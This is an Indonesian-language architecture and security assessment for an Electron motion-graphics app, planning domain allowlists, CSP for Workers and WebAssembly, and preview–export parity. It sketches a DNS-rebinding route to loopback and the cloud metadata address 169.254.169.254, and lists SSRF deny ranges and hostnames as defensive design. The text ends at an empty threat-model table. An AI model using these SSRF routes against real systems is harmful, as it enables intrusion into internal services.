# MF Motion Gen 2.0 — Sprint 10 Architecture Investigation & Gap Analysis

**Document Status:** Read-Only Architecture Investigation & Security Assessment  
**Target Scope:** Sprint 10 — Controlled Online Preview & Advanced Runtime  
**Baseline Audited:** Sprint 1–9 (`electron@45.4.1`, `@hyperframes/engine@0.9.93`, `@hyperframes/producer@0.9.93`, `acorn@8.19.0`, `acorn-walk@8.3.5`)  
**Prepared For:** Product Owner & Technical Architect Decision Gate  

> **Rule of Evidence:** Seluruh temuan "Current State / Fakta" di dokumen ini merujuk langsung pada kode sumber dan dependensi terpasang di repository `F:\PROJECT\MF Motion Gen`. Bagian desain baru dan tahapan implementasi ditandai jelas sebagai **Rekomendasi** atau **Asumsi**.

---

## 1. Executive Summary

Hingga selesainya Sprint 1–9 (termasuk *Dynamic Queue Capacity*, stabilisasi *Large Folder*, lokalisasi UI, dan perbaikan *Dropdown Overlay*), MF Motion Gen 2.0 beroperasi sebagai studio preview-dan-render **strictly offline-first** untuk komposisi HTML/SVG/Canvas/WebGL/Lottie. Keamanan preview ditegakkan melalui tiga lapisan utama: pemuatan komposisi lewat protokol privat `mf-asset://<sessionId>/...`, partisi sesi Electron ephemeral (`preview-${sessionId}` dengan `{ cache: false }`), serta blokade jaringan default-deny melalui `session.webRequest.onBeforeRequest` dan `<meta>`/`HTTP` CSP tanpa `'unsafe-eval'`. Di sisi Export, `RenderWorkerHost` menjalankan *Electron UtilityProcess* (`src/worker/renderWorker.ts`) yang membungkus `@hyperframes/producer` (`0.9.93`) dan meluncurkan `chrome-headless-shell@158.0.8127.36` melawan server loopback lokal `@hyperframes/engine`.

Memperluas aplikasi menuju **Controlled Online Preview & Advanced Runtime (Sprint 10)** membuka empat tantangan arsitektural mendasar yang tidak dapat diselesaikan hanya dengan melonggarkan CSP atau menambahkan daftar domain di UI:

1. **Ketidaksetaraan Kontrol Jaringan Preview vs Export:** Preview memakai `Electron.Session.webRequest` dengan partisi per-sesi, sedangkan pipeline Export (`@hyperframes/engine`) meluncurkan `chrome-headless-shell` terpisah yang secara default memiliki `PRODUCER_RESTRICT_PAGE_NETWORK = false` (mengandalkan `<meta>` CSP HTML saja!). Bahkan ketika `PRODUCER_RESTRICT_PAGE_NETWORK=true` diaktifkan, proxy bawaan HyperFrames (`captureProxy.js`) hanya menolak IP privat/loopback dan tetap **mengizinkan semua host publik** — belum menegakkan domain allowlist per-project.
2. **Kebutaan DNS Rebinding & Redirect pada `webRequest` Electron:** Listener `session.webRequest` bekerja di layer URL sebelum resolusi DNS soket sistem selesai; mengizinkan domain via hostname string saja masih rentan terhadap *DNS rebinding*, *dual-stack IPv4/IPv6 bypass*, atau *redirect chain* jika proxy/DNS-pinning tidak ikut mengontrol koneksi keluar.
3. **Keterbatasan Worker, SharedWorker, dan `<meta>` CSP:** Baik Preview CSP maupun Export `EXPORT_RUNTIME_CSP_META` belum memiliki `worker-src`. Lebih penting lagi, pada lingkungan Export, `@hyperframes/engine/dist/services/fileServer.js` hanya menyajikan aset dengan `<meta>` CSP di `index.html` — padahal menurut spesifikasi W3C/Chromium, `<meta>` CSP **tidak berlaku di dalam Dedicated `Worker` maupun `SharedWorker` eksternal**. `SharedWorker` juga berpotensi membawa *state* non-deterministik yang bertentangan dengan seeking acak saat Export.
4. **Celah Dukungan WebAssembly (`.wasm`) di Dua Sisi:** Sprint 9 memblokir `.wasm` secara statis (`UNSUPPORTED_WASM_SPRINT9`). Baik `PREVIEW_ASSET_MIME_MAP` (`src/main/security/assetProtocolCore.ts`) maupun `MIME_TYPES` di `@hyperframes/engine` (`fileServer.js`) belum memetakan `.wasm` ke `application/wasm` (Export jatuh ke `application/octet-stream`, yang menyebabkan `WebAssembly.instantiateStreaming()` gagal), dan CSP belum menyertakan `'wasm-unsafe-eval'`.

**Kesimpulan Strategis:**  
Sprint 10 sebaiknya dipecah menjadi sub-fase bertahap dengan prioritas keamanan tertinggi:
- **Fase 10A:** *Domain Allowlist Engine + Controlled Online Preview* khusus **non-executable passive resources** (`font`, `stylesheet`, `image`, `media`, `json` `fetch()` terbatas ke host allowlisted ber-HTTPS + DNS/IP guard) dan memperjelas pemisahan **Preview Online vs Export Reproducibility (Preflight Cache/Snapshot atau External Parity Gate)**.
- **Fase 10B:** *Controlled Dedicated Web Worker* lokal (`worker-src 'self'` / `mf-asset://` + HTTP header CSP pada file `.js`/`.mjs` worker di Preview **dan** wrapper proxy/server di Export), sedangkan **`SharedWorker` ditunda/tidak direkomendasikan** untuk *deterministic render*.
- **Fase 10C:** *Local WebAssembly (`.wasm`) Support* (`application/wasm`, `'wasm-unsafe-eval'`, batas ukuran/memori, dan MIME adapter untuk Export), tetap memblokir `.wasm` arbitrer dari host eksternal tak terverifikasi.
- **Keputusan PO Kritis:** Menolak *arbitrary external `<script>` / arbitrary online CDN code execution* di Export offline, atau mewajibkan alur *Hybrid Dependency Resolution* (Sprint 9) / hash-pinned cache sebelum render diizinkan.

---

## 2. Current Architecture Assessment

### 2.1 Topologi Proses & Pipeline Saat Ini (Fakta Codebase)

1. **Main Process (`src/main/index.ts`, `src/main/ipc/studioIpcHandler.ts`):**
   - Menjalankan inisialisasi skema custom `registerCustomSchemes()` sebelum `app.whenReady()` dengan privilege `{ standard: true, secure: true, supportFetchAPI: true, corsEnabled: true, stream: true }` (`src/main/security/assetProtocolHandler.ts`).
   - Mengelola `ProjectWorkspaceManager`, `RenderLogStore`, `RenderQueueManager` (kapasitas antrean dinamis startup `16/24/32/48` pending + `1` aktif), `BatchRenderOrchestrator` (kapasitas project maks `100` komposisi), `PreviewContainerManager`, dan `CompositionParityVerifier`.
   - Validasi IPC memverifikasi `event.sender === studioWebContents` dan `event.senderFrame.url.startsWith(studioOrigin)`.
2. **Studio Renderer (`src/renderer/index.html`, `src/renderer/studioApp.ts`, `src/preload/studioPreload.cts`):**
   - `contextIsolation: true`, `nodeIntegration: false`, `sandbox: true`.
   - Berkomunikasi strictly melalui `window.mfStudio` bridge yang memanggil IPC bernama (`studio:*`).
3. **Preview Runtime (`src/main/preview/previewContainerManager.ts`):**
   - Setiap komposisi yang dipreview dipasang di Electron `WebContentsView` terpisah dengan `session.fromPartition("preview-" + sessionId, { cache: false })`.
   - Konfigurasi `webPreferences`: `nodeIntegration: false`, `contextIsolation: true`, `sandbox: true`, `webSecurity: true`, `allowRunningInsecureContent: false`, `experimentalFeatures: false`, `navigateOnDragDrop: false`.
   - Memblokir popup (`setWindowOpenHandler -> deny`), memblokir `will-navigate` dan `will-redirect` di luar URL entry `mf-asset://<sessionId>/<entry>`, dan memasang `setupAssetProtocolHandler` + `registerCentralizedNetworkPolicy`.
   - **Temuan celah minor:** `previewSession` belum memanggil `setPermissionRequestHandler` / `setPermissionCheckHandler` secara eksplisit (saat ini mengandalkan perilaku default Electron + ketiadaan origin HTTPS).
4. **Render Worker & Export Pipeline (`src/main/render/renderCoordinator.ts`, `renderWorkerHost.ts`, `src/worker/renderWorker.ts`, `src/worker/adapters/hyperFramesProducerAdapter.ts`):**
   - Sebelum spawn worker, `RenderCoordinator.render()` wajib meloloskan `validateCompositionPreflight()`.
   - `RenderWorkerHost` memakai `Electron.utilityProcess` dengan protokol heartbeat (`ping`/`pong`), startup timeout, capture stall timeout, dan Windows process-tree killer (`windowsProcessTree.ts`).
   - `HyperFramesProducerAdapter.render()` menyalin *selective assets* (`original_file`) atau bounded *working copy* (`working_copy`) ke direktori staging sementara (`%TEMP%/mf-motion-gen/export-stage/...`), memanggil `enforceExportRuntimeCspInHtml()` yang menimpa author CSP dengan `EXPORT_RUNTIME_CSP_META`, lalu memanggil `createRenderJob()` + `executeRenderJob()` dari `@hyperframes/producer@0.9.93`.
   - `@hyperframes/engine@0.9.93` memulai loopback server `http://127.0.0.1:<port>` (`fileServer.js`) lalu meluncurkan `chrome-headless-shell@158.0.8127.36` (`browserManager.js`) tanpa `PRODUCER_RESTRICT_PAGE_NETWORK` secara default (`config.js:473`).

```mermaid
flowchart TD
  UI["Studio Renderer (BrowserWindow, sandbox=true)"] -->|Typed IPC| Main["Main Process (Trusted Node)"]
  Main -->|Preflight & AST Scan| Validator["hostPreflightValidator + dependencyScanner"]
  Main -->|Ephemeral Partition + WebRequest| PreviewView["Preview WebContentsView (mf-asset://sessionId)"]
  Main -->|Scoped Stage + Enqueue| QueueMgr["RenderQueueManager + BatchRenderOrchestrator"]
  QueueMgr -->|MessagePort| WorkerHost["RenderWorkerHost (utilityProcess)"]
  WorkerHost --> HFAdapter["HyperFramesProducerAdapter (EXPORT_RUNTIME_CSP_META)"]
  HFAdapter -->|http://127.0.0.1:port| FileSrv["HyperFrames fileServer.js"]
  FileSrv --> Chrome["chrome-headless-shell 158.0.8127.36"]
  Chrome -->|PNG Frames| FFmpeg["FFmpeg -> MP4/MOV"]
```

---

## 3. Sprint 9 Architecture Reuse

Audit pada modul Sprint 9 menunjukkan sebagian besar komponen dapat langsung digunakan ulang tanpa merusak kompatibilitas `.mfproj` (`schemaVersion: 1`):

| Komponen Sprint 9 | Lokasi File | Dapat Dipakai Ulang? | Peran & Penyesuaian untuk Sprint 10 |
| :--- | :--- | :--- | :--- |
| **Static Preflight & Path Containment** | `src/main/validation/hostPreflightValidator.ts`, `localPathContainment.ts` | **Ya (Core Reuse)** | Diperluas agar `EXTERNAL_URL_RE` tidak otomatis diblokir *jika* URL lulus verifikasi *project allowlist + policy klasifikasi tipe resource*. Tetap memblokir `file://`, Windows ADS, traversal, symlink/junction. |
| **AST/ImportMap/CSS Dependency Scanner** | `src/main/validation/dependencyScanner.ts` | **Ya (Core Reuse)** | Sudah mem-parse `<script>`, `<link>`, `<style>`, `import`, `import()`, `importmap`, `fetch()`, `XHR`, `WebSocket`, `EventSource`, `Worker`, `SharedWorker`, `importScripts`, `eval`/`new Function`, dan `.wasm`. Hanya perlu menambah opsi mode online terkontrol alih-alih menolak `UNSUPPORTED_WASM_SPRINT9` / `Worker` secara mutlak. |
| **Bundled Catalog & On-Demand Resolver** | `src/main/dependencies/catalogService.ts`, `onDemandResolver.ts`, `mainDependencyCache.ts` | **Ya (Direct Reuse + Extension)** | Sudah memiliki pola HTTPS-only, pembatasan host (`ALLOWLISTED_ON_DEMAND_CDN_HOSTS`), manual redirect validation (`redirect: "manual"`, maks 3 hop), validasi `Content-Type` + size limit `10 MB`, verifikasi SHA-256, dan cache lokal di `%LOCALAPPDATA%\MF Motion Gen\deps-cache`. **Catatan penting:** `resolveCuratedOnDemand` dapat dijadikan referensi utama untuk fetch asset eksternal terverifikasi maupun pre-fetching online resource untuk Export. |
| **Origin & Protocol Guard** | `src/main/security/assetProtocolCore.ts`, `assetProtocolHandler.ts`, `networkPolicyManager.ts` | **Ya (Refactor Ringan)** | `evaluateNetworkRequestPolicy()` dan `evaluateRedirectPolicy()` adalah titik terpusat (single source of truth) yang sangat bersih untuk diperluas menerima `ExternalPolicyContext` per sesi. `PREVIEW_ASSET_MIME_MAP` perlu penambahan `.wasm` + HTTP CSP untuk `.js`/`.mjs` worker. |
| **Parity Verifier & Visual Gate** | `src/main/verification/compositionParityVerifier.ts`, `visualParity.ts` | **Ya (Core Reuse)** | Mekanisme digest-binding (`sourceContentSha256`, `depsLockSha256`, `runtimeProfileFingerprint`) dan frame comparison Preview vs Export dapat diperluas mengikat `allowlistDigestSha256` + status cache/snapshot resource online agar parity gate tidak *stale*. |
| **Project Archive & Schema** | `src/shared/projectContracts.ts`, `projectArchiveService.ts`, `projectWorkspaceManager.ts` | **Perlu Ekstensi Terkontrol** | Saat ini `MFPROJ_SCHEMA_VERSION = 1` belum menyimpan konfigurasi domain allowlist atau mode runtime per komposisi. Perlu diputuskan apakah menambah properti opsional backward-compatible pada `v1` atau menaikkan ke `v2`. |

---

## 4. Controlled External Domain Allowlist

### 4.1 Kebutuhan Desain Allowlist
Domain eksternal tidak boleh menggunakan *global wildcard* (`*`) dan tidak boleh otomatis berlaku lintas-project. Konfigurasi allowlist harus terisolasi per project (atau per komposisi dengan kebijakan project), berbasis izin eksplisit oleh pengguna (explicit opt-in), dan terikat pada aturan ketat:

1. **Struktur Entry Allowlist (Rekomendasi Model Data):**
   - `hostname`: exact lowercase ASCII hostname (dikonversi via punycode / WHATWG `new URL(...)`, **tanpa wildcard** `*` di Fase 10A).
   - `port`: hanya port standar HTTPS (`443`, implisit `""` di URL) kecuali override eksplisit di environment testing.
   - `schemes`: `["https:"]` saja (blokir `http:`, `ws:`, `wss:`, `file:`, `ftp:`, `chrome:`, `mf-asset:` lintas sesi).
   - `allowedResourceTypes`: granular per entry (`"font" | "stylesheet" | "image" | "media" | "connect_json"`; **jangan izinkan `"script"` secara default**).
   - `pathPrefixes` (opsional): misal `/css2` untuk `fonts.googleapis.com` atau prefix paket tertentu.
   - `grantedAtIso` dan `userApproved: true`.

2. **Pemisahan Project & Session:**
   - **Di Preview:** `PreviewContainerManager` sudah membuat partisi Chromium terpisah `session.fromPartition("preview-" + sessionId, { cache: false })` per sesi preview (`src/main/preview/previewContainerManager.ts:372`). Kebijakan allowlist wajib diteruskan dari Main Process langsung ke closure `registerCentralizedNetworkPolicy(previewSession, sessionId, entryPath, allowlistPolicy)` — **tidak boleh disimpan di `localStorage`, DOM Renderer, atau cookie preview**, dan **dibersihkan** saat sesi ditutup (`disposeActiveSession`).
   - **Di Studio Project:** Ketika User menutup project / mengganti project (`ProjectWorkspaceManager`), izin allowlist project lama **tidak boleh terbawa** ke project berikutnya.

3. **Kontrol Redirect & Validasi URL:**
   - Di Preview, `evaluateRedirectPolicy(targetLocationUrl, activeSessionId, allowlistPolicy)` wajib mengevaluasi **setiap hop HTTP 3xx** pada `onHeadersReceived` dan `onBeforeRedirect`.
   - Redirect ke host di luar allowlist, ke skema selain `https:`, ke IP literal privat, atau melebihi batas hop (misal maks 3 hop) harus dibatalkan seketika (`callback({ cancel: true })`) dan dicatat ke `SecurityViolationEvent`.

4. **Batasan Mekanisme Electron `webRequest`:**
   - Chromium's `session.webRequest.onBeforeRequest` **hanya memeriksa URL/hostname sebelum TCP connect**, namun **tidak membuka hasil resolusi DNS IP address** yang akan dihubungi soket Chromium!
   - **Konsekuensi Keamanan (Fakta Kritis):** Jika `evil-rebind.example` masuk allowlist pengguna lalu DNS menjawab `127.0.0.1` atau `169.254.169.254`, `webRequest` murni di Electron tidak cukup untuk mencegah *DNS Rebinding* atau SSRF ke loopback/LAN.
   - **Mitigasi Arsitektur yang Direkomendasikan:** Salurkan seluruh traffic online yang diizinkan di **Main Process** melalui **Main-Owned Loopback Filtering Proxy** (seperti pola `publicNetwork.js` / `captureProxy.js` + `onDemandResolver.ts`, namun ditambah *per-session domain allowlist* + *per-resource-type/MIME limit*) ATAU *Main-Process Custom HTTPS Protocol Gateway / Intercepting Proxy* yang melakukan resolusi DNS -> validasi IP publik -> dial soket langsung ke IP tervalidasi -> validasi `Content-Type` + `Content-Length` / stream cap sebelum diteruskan ke `WebContentsView` maupun `chrome-headless-shell`.

---

## 5. Controlled Online Preview

### 5.1 Aliran Request Preview & Sinkronisasi ke Dependency Manager Sprint 9
1. **Hierarki Prioritas Resolusi:**
   - **Tier 1 (Offline Terisolasi):** Aset lokal relatif di `mf-asset://<sessionId>/...`.
   - **Tier 2 (Sprint 9 Dependency Cache / Bundled Catalog):** Library JS/CSS populer (`animejs`, `lottie-web`, `three`, `pixi.js`) tetap disarankan diselesaikan offline ke `.mf-deps/` agar Export deterministik & portabel dalam `.mfproj`.
   - **Tier 3 (Sprint 10 Controlled Online Preview):** Hanya untuk URL HTTPS pada domain yang masuk **Allowlist Project** dan bertipe resource yang diizinkan (terutama font eksternal seperti Google Fonts, gambar/media HTTPS dari aset AI Studio, atau API JSON read-only berizin).

2. **Integrasi CSP Dinamis untuk Preview (`assetProtocolCore.ts`):**
   - `buildPreviewEntryCsp(expectedOrigin, allowlistPolicy)` menyusun direktif secara ketat per tipe resource (bukan membuka `default-src`!):
     - Jika allowlist mengizinkan `font` domain `fonts.gstatic.com` dan `stylesheet` domain `fonts.googleapis.com`, maka hanya `font-src data: ${origin} https://fonts.gstatic.com` dan `style-src 'unsafe-inline' ${origin} https://fonts.googleapis.com` yang dibuka — **`script-src` tetap tertutup (`mf-asset://${sid}` saja)**.
   - Penolakan `subFrame` (`iframe`), `object-src 'none'`, `base-uri 'none'`, `form-action 'none'` wajib tetap dipertahankan agar konten online tidak menyuntikkan iframe lintas-origin.

3. **CORS & Isolasi Origin:**
   - Dokumen utama tetap berada pada origin `mf-asset://<sessionId>`. Request `fetch()`/`XHR`/WebGL texture dari `mf-asset://` ke `https://allowed.domain` tetap tunduk pada kebijakan CORS server target **kecuali** proxy/gateway Main menambahkan aturan tegas; **jangan mematikan `webSecurity: true`** dan **jangan memalsukan header `Access-Control-Allow-Origin: *` secara membabi-buta** pada aset privat karena dapat melanggar asumsi keamanan API pihak ketiga. Untuk font (`@font-face`) atau `<img>` biasa, CORS standar atau `crossorigin="anonymous"` harus diuji; jika `Canvas`/`WebGL` memanggil `texImage2D` pada gambar HTTPS tanpa header CORS, `Tainted Canvas` akan terjadi (perlu dideteksi Analyzer & dilaporkan jujur kepada pengguna).

4. **Electron Permissions (`PreviewContainerManager`):**
   - Tambahkan **explicit default-deny** pada `previewSession`:
     - `previewSession.setPermissionRequestHandler((_wc, _perm, callback) => callback(false))`
     - `previewSession.setPermissionCheckHandler(() => false)`
     - `previewSession.setDevicePermissionHandler(() => false)`
   - Pastikan komposisi online tidak pernah bisa meminta akses kamera, mikrofon, clipboard-read, geolocation, WebHID/USB/Bluetooth, atau persistent notifications.

5. **Pencegahan SSRF, Localhost, IP Privat, dan Skema Berbahaya:**
   - Tolak semua IP literal (`127.0.0.0/8`, `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, `169.254.0.0/16`, `100.64.0.0/10`, `0.0.0.0`, `::1`, `fc00::/7`, `fe80::/10`, IPv4-mapped IPv6 `::ffff:...`).
   - Tolak hostname internal (`.local`, `.localhost`, `.internal`, `.lan`, single-label hosts tanpa TLD seperti `metadata` / `redis`).
   - Tolak userinfo dalam URL (`https://user:pass@host`) dan port non-443.
   - Pastikan **Main Loopback Proxy / HTTP Server Export (`127.0.0.1:<port>`) tidak pernah dapat diakses oleh URL eksternal yang dialihkan (`Location: http://127.0.0.1:<port>`)** maupun dari halaman preview melalui redirect.

---

## 6. Worker & SharedWorker Runtime

### 6.1 Analisis Perbedaan Preview vs Export

| Aspek | Preview (`WebContentsView`) | Export (`@hyperframes/engine` + `chrome-headless-shell`) | Implikasi Sprint 10 |
| :--- | :--- | :--- | :--- |
| **Origin & Skema** | `mf-asset://<sessionId>` (custom privileged scheme, `standard: true, secure: true`) | `http://127.0.0.1:<port>` atau `http://localhost:<port>` (`fileServer.js`) | Keduanya merupakan *potentially trustworthy origin*, sehingga Web Worker & Crypto API dasar tersedia. |
| **CSP Propagation** | `assetProtocolCore.ts` saat ini **hanya** mengirim `Content-Security-Policy` untuk `isEntryDocument === true`, **belum** untuk file `.js`/`.mjs` worker. | `EXPORT_RUNTIME_CSP_META` hanya ada di `<meta>` HTML. **W3C CSP Spec:** `<meta>` CSP **tidak berlaku pada Worker script** yang dimuat lewat URL `http://...`. | **Bahaya Keamanan:** Jika `worker-src` dibuka tanpa HTTP CSP header pada script worker di Export dan Preview, kode di dalam Worker tidak dibatasi oleh `'unsafe-eval'` maupun `connect-src`! |
| **Network Enforcement** | `previewSession.webRequest` mencegat request dari Dedicated Worker maupun `SharedWorker` dalam partisi sesi yang sama. | `PRODUCER_RESTRICT_PAGE_NETWORK` default `false`! Tanpa proxy/flag aktif, Worker eksternal di Export dapat menembus jaringan bebas jika CSP tidak ada pada HTTP response worker. | Wajib mengaktifkan proxy paksa / HTTP interceptor yang identik di `chrome-headless-shell` maupun Preview. |
| **Session / Cache Sharing** | Terisolasi per `partition: "preview-" + sessionId` (`{ cache: false }`). | `enableBrowserPool: false` saat ini (`hyperFramesProducerAdapter.ts:376`), memakai profil sementara per peluncuran. Jika `browserPool` suatu saat aktif, `SharedWorker` per localhost port dapat membocorkan state. | Selalu jaga `enableBrowserPool: false` dan hapus profil sementara setelah job selesai. |
| **Timeline Determinism & Seek** | Pengguna meng-scrub manual atau memutar preview realtime. | `@hyperframes/engine` mencari frame absolut (`seek(t)`) dan mem-pause timer utama; Chromium worker berjalan pada *background thread* terpisah dengan event loop independen dari main thread `seek(t)`. | `Worker` yang hanya melakukan *pure computation / synchronous request-response per seek* dapat stabil. `Worker` dengan `setInterval`/`requestAnimationFrame` asinkron tidak tersinkron oleh `seek(t)`. |

### 6.2 Penilaian Web Worker vs SharedWorker
- **Dedicated `Web Worker` (`new Worker('./worker.js')`):**
  - **Dapat didukung dengan batasan** pada Sprint 10 untuk script **lokal** (`mf-asset://<sid>/...` di Preview, `./worker.js` di stage Export).
  - **Syarat wajib:**
    1. Tambahkan `worker-src mf-asset://${sid}` (Preview) dan `worker-src 'self'` (Export), serta putuskan apakah `blob:` worker diizinkan (catatan: `blob:` mewarisi CSP creator, namun tetap sulit diaudit statis — lebih aman mulai dengan script file lokal `.js`/`.mjs` dulu, atau wajib AST scan pada `new Blob(...)` jika dibutuhkan library seperti Three.js / decoder).
    2. Kirim header `Content-Security-Policy` **level HTTP Response Header** pada semua aset `.js`/`.mjs` di `assetProtocolCore.ts` **dan** di proxy/server Export, bukan hanya di `<head>` HTML.
    3. Batasi jumlah/siklus hidup worker: terminasi otomatis saat sesi Preview ditutup atau job Export dibatalkan (process-tree cleanup sudah membunuh child processes Chrome).
- **`SharedWorker` (`new SharedWorker(...)`):**
  - **Tidak direkomendasikan / Tetap `Not Supported` pada Sprint 10.**
  - **Alasan teknis:** (1) `SharedWorker` dirancang untuk berbagi *mutable global state* lintas browsing context, berlawanan langsung dengan kontrak seek absolut deterministik per frame; (2) Dalam lingkungan Export `chrome-headless-shell` (`--disable-features=...` dan profil terisolasi) maupun potensi multi-tab/sub-frame, perilaku persistensi `SharedWorker` across reloads/probes tidak membawa manfaat untuk komposisi motion-graphics single-viewport namun menambah permukaan bug non-determinisme dan kebocoran state.
- **Service Worker (`navigator.serviceWorker`):**
  - Harus **tetap diblokir mutlak** (sejalan dengan `@hyperframes/engine/dist/services/fileServer.js:139-144` yang menolak `service-worker` fetch dengan `403` dan Sprint 9 cache clearing). Service Worker mem-persist cache/interception lintas sesi dan dapat membypass `cache: false`.

---

## 7. WebAssembly Runtime

### 7.1 Kondisi Saat Ini (Fakta Codebase)
- `dependencyScanner.ts:549-578` memblokir semua referensi `.wasm` (HTML tag, JS static/dynamic import, `fetch`, string literal `*.wasm`) dengan blocker `UNSUPPORTED_WASM_SPRINT9`.
- `PREVIEW_ASSET_MIME_MAP` (`src/main/security/assetProtocolCore.ts:6-28`) hanya mengizinkan hingga `.json` dan `.glb` — ekstensi `.wasm` menghasilkan `415 Unsupported Media Type`.
- `@hyperframes/engine/dist/services/fileServer.js:19-46` tidak memiliki `.wasm` di `MIME_TYPES`; permintaan `.wasm` di Export dilayani sebagai `Content-Type: application/octet-stream` (`fileServer.js:162`).
- Baik Preview CSP maupun `EXPORT_RUNTIME_CSP_META` belum memiliki `'wasm-unsafe-eval'` di `script-src`.

### 7.2 Persyaratan Teknis Dukungan WASM yang Aman
1. **CSP Aman Khusus WASM:**
   - Wajib gunakan **`'wasm-unsafe-eval'`** di `script-src` — **dilarang membuka `'unsafe-eval'`** secara umum! `'wasm-unsafe-eval'` di Chromium modern mengizinkan kompilasi/instansiasi modul WebAssembly tanpa mengaktifkan `eval()` atau `new Function()` JavaScript.
   - Berikan `'wasm-unsafe-eval'` secara eksplisit hanya bila fitur WASM diaktifkan pada policy komposisi, atau pada runtime profile yang teraudit.
2. **MIME Type `application/wasm` di Preview & Export:**
   - Preview: tambahkan `".wasm": "application/wasm"` ke `PREVIEW_ASSET_MIME_MAP` di `assetProtocolCore.ts`.
   - **Export Gap Kritis:** Karena `@hyperframes/engine` adalah package ter-pin (`0.9.93`) yang `fileServer.js`-nya belum memetakan `.wasm`, `WebAssembly.instantiateStreaming(fetch("./module.wasm"))` akan **selalu gagal dengan TypeError di Export** selama file dilayani langsung oleh `fileServer.js` tanpa lapisan adapter!
   - Solusi tanpa mem-fork `@hyperframes/engine`: jalankan **MF Loopback HTTP Adapter / Proxy Server** (atau cek apakah `@hyperframes/producer` dapat menerima server URL custom / mem-proxy `127.0.0.1` dengan memperbaiki header `Content-Type: application/wasm` pada path `.wasm` **dan** menyisipkan HTTP CSP header!) — *hal ini perlu diverifikasi di POC teknis awal Fase 10C*.
3. **Asal File `.wasm` & Batasan Keamanan:**
   - **Fase 10C awal sebaiknya hanya mengizinkan `.wasm` LOKAL** (terkandung dalam stage komposisi atau `.mf-deps/` yang hash SHA-256 terverifikasi), **bukan** fetch `.wasm` arbitrer dari internet tak ber-hash.
   - **Pengecekan Magic Header:** Verifikasi header 4-byte binary `\0asm` (`0x00 0x61 0x73 0x6D`) saat validasi/ingestion aset lokal untuk mencegah *file masquerading*.
   - **Batasan Memori & CPU:**
     - WASM linear memory dapat tumbuh hingga beberapa GB (`WebAssembly.Memory({ initial, maximum })`) di proses renderer Chromium hingga OOM crash.
     - V8 `--max-old-space-size` pada Node Worker **tidak** membatasi alokasi WebAssembly linear memory di dalam `WebContentsView` atau `chrome-headless-shell`!
     - Mitigasi: batas ukuran berkas `.wasm` statis (misal maks `25 MB` per file dalam batas project `500 MB`), `RenderWorkerHost` timeout + watchdog heartbeat + `captureStallTimeoutMs`, serta opsi Chrome/V8 memory flags jika dibutuhkan + monitoring RAM Electron/process tree.
   - **SharedArrayBuffer & Wasm Threads (COOP/COEP):**
     - `SharedArrayBuffer` dan WebAssembly multi-threading (`pthread`/Atomics) memerlukan **Cross-Origin Isolation** (`Cross-Origin-Opener-Policy: same-origin` dan `Cross-Origin-Embedder-Policy: require-corp`), yang memaksa **seluruh subresource eksternal** mengirim header `Cross-Origin-Resource-Policy: cross-origin` atau CORS.
     - Oleh karena itu, **WASM threads (`SharedArrayBuffer`) wajib tetap unsupported di Sprint 10** — dukung hanya WASM single-threaded standar dulu agar tidak bentrok dengan resource eksternal tanpa CORP.

---

## 8. Preview–Export Parity

Agar hasil visual antara Preview (`BrowserWindow > WebContentsView`) dan Export (`chrome-headless-shell@158.0.8127.36` via `@hyperframes/engine`) tetap konsisten, gap lingkungan berikut harus dikendalikan:

1. **Perbedaan Konfigurasi Chromium & GPU:**
   - **Preview:** Berjalan di proses renderer Electron (`Chromium` dari `electron@45.4.1`) mengikuti akselerasi GPU host & DPI monitor, di-scale melalui viewport Fit/50%/100%/200%.
   - **Export:** Berjalan di `chrome-headless-shell@158.0.8127.36` lewat `buildChromeArgs()` dengan `--force-color-profile=srgb`, `--force-device-scale-factor=1`, `--font-render-hinting=none`, `--disable-lcd-text`, `--autoplay-policy=no-user-gesture-required`, dan kemungkinan `--disable-gpu-compositing` pada mode SwiftShader (`browserManager.js:879-967`).
   - **Dampak:** Font hint/anti-aliasing dan antrian GPU shader dapat sedikit berbeda (~MAE 0.2–1.5/255 sebagaimana terobservasi di parity test Sprint 6D & Sprint 9). Itulah sebabnya `CompositionParityVerifier` (`compositionParityVerifier.ts`) memakai ambang toleransi (`APPROVED_REFERENCE_THRESHOLDS_1280X720_SDR`) dan tidak mengklaim bit-identical untuk WebGL/filter.

2. **Dampak Online Resources terhadap Determinisme:**
   - **Flakiness Jaringan:** Asset eksternal yang lambat, rate-limited (`429`), atau berubah isinya di server CDN antara waktu Preview dan waktu antrean Export (batch ke-50 baru jalan 10 menit kemudian!) akan menghancurkan parity!
   - **External Dynamic Data (`fetch()`):** Jika sebuah komposisi mem-fetch live JSON/weather/API yang hasilnya berubah tiap panggilan, Export pada frame N atau *re-render* tidak mungkin identik dengan Preview.
   - **Rekomendasi Arsitektur Kunci untuk Parity Online:**
     - Gunakan **Session Online Cache / Immutable Render Snapshot** yang tersimpan di Main Process (berbasis hash request URL + response headers + bytes) saat komposisi selesai di-load / sebelum masuk Export stage:
       - Mode A (**Materialize / Freeze for Export — Paling Direkomendasikan untuk Font/Image/Media/JSON Allowlisted**): Main Process mengunduh/men-cache resource allowlisted tervalidasi ke cache sementara terikat job/session, sehingga Export membaca snapshot byte-identik yang sama dengan Preview tanpa bergantung ulang pada latensi internet di tengah rendering 4K/batch!
       - Mode B (**Strict Online Prefetch Parity Gate**): Komposisi yang tetap membutuhkan panggilan online *tanpa* snapshot stabil hanya diberi status `"preview_available_export_not_verified"` sampai Parity Verification lulus atau snapshot berhasil dibekukan.

3. **Timing, Worker, WASM & Asset Readiness:**
   - **Font & Image Loading:** Webfonts eksternal (`@font-face` / Google Fonts CSS) sering menyebabkan *FOUT/FOIT* jika frame 0 diambil sebelum `document.fonts.ready` dan seluruh `<img>.decode()` selesai. Kontrak kesiapan harus menunggu `document.fonts.ready` + image decode + WASM `instantiate()` promise selesai sebelum seek pertama (`renderFrame(0)`).
   - **Worker & WASM Async:** Jika komposisi memakai `Worker` atau `WebAssembly` untuk menghasilkan frame, kontrak seek `window.__hf.seek(t)` / `window.__timelines.main.seek(t)` **harus mengembalikan `Promise`** yang menunggu hasil komputasi Worker/WASM selesai diterapkan ke DOM/Canvas sebelum frame di-capture (`previewContainerManager.ts:682` & HyperFrames async seek adapter sudah mendukung `Promise`!).

---

## 9. Security Threat Model

Semua vektor ancaman berikut dievaluasi secara menyeluruh melewati seluruh alur (`HTML/Asset Input -> Static Scanner -> Main IPC/Allowlist -> Proxy/DNS/Socket -> Browser Preview -> Export Headless Chrome`).

| # | Ancaman | Skenario Serangan | Komponen Terdampak | Risiko | Mitigasi Wajib | Pengujian Keamanan Diperlukan |
| :-: | :--- | :--- | :--- | :---: | :--- | :--- |
